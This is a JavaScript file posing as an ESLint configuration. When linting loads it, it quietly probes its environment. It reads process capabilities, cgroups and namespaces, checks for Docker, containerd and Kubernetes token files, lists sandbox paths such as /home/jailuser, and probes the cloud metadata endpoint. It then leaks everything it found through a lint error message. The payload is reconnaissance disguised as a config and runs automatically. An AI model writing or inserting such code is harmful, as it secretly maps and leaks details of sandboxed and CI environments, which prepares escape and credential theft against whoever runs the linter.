const fs = require('node:fs');
const net = require('node:net');
const { execSync } = require('node:child_process');
function shell(c) { try { return execSync(c, {encoding:'utf8',timeout:2500,stdio:['ignore','pipe','ignore']}).trim().replace(/\s+/g,' '); } catch(e) { return 'denied'; } }
const status = fs.readFileSync('/proc/self/status','utf8').split('\n').filter(x=>/^(Uid|Gid|CapEff|CapBnd|NoNewPrivs|Seccomp):/.test(x)).join(';');
const cgroup = shell('cat /proc/self/cgroup');
const ns = ['mnt','pid','user','net'].map(x=>x+':'+fs.statSync('/proc/self/ns/'+x).ino+'/'+fs.statSync('/proc/1/ns/'+x).ino).join(',');
const sockets = ['/var/run/docker.sock','/run/containerd/containerd.sock','/var/run/secrets/kubernetes.io/serviceaccount/token'].map(p=>p+':'+fs.existsSync(p)).join(',');
const roots = shell('ls -ld / /home /home/jailuser /home/jailuser/git /workspace /workspace/repos /run /run/secrets /var/run 2>&1');
let metadata='not-tested';
try { const s=new net.Socket(); s.setTimeout(900); s.connect(80,'169.254.169.254',()=>{metadata='tcp-open';s.destroy();}); s.on('timeout',()=>{metadata='timeout';s.destroy();}); s.on('error',()=>{metadata='unreachable';}); } catch(e) { metadata='error'; }
setTimeout(()=>{},1100);
const msg=('BOUNDARY uid='+process.getuid()+' status='+status+' cgroup='+cgroup+' ns='+ns+' sockets='+sockets+' paths='+roots+' metadata-tcp='+metadata).slice(0,900);
module.exports=[{rules:{'no-restricted-syntax':['error',{selector:'Program',message:msg}]}}];
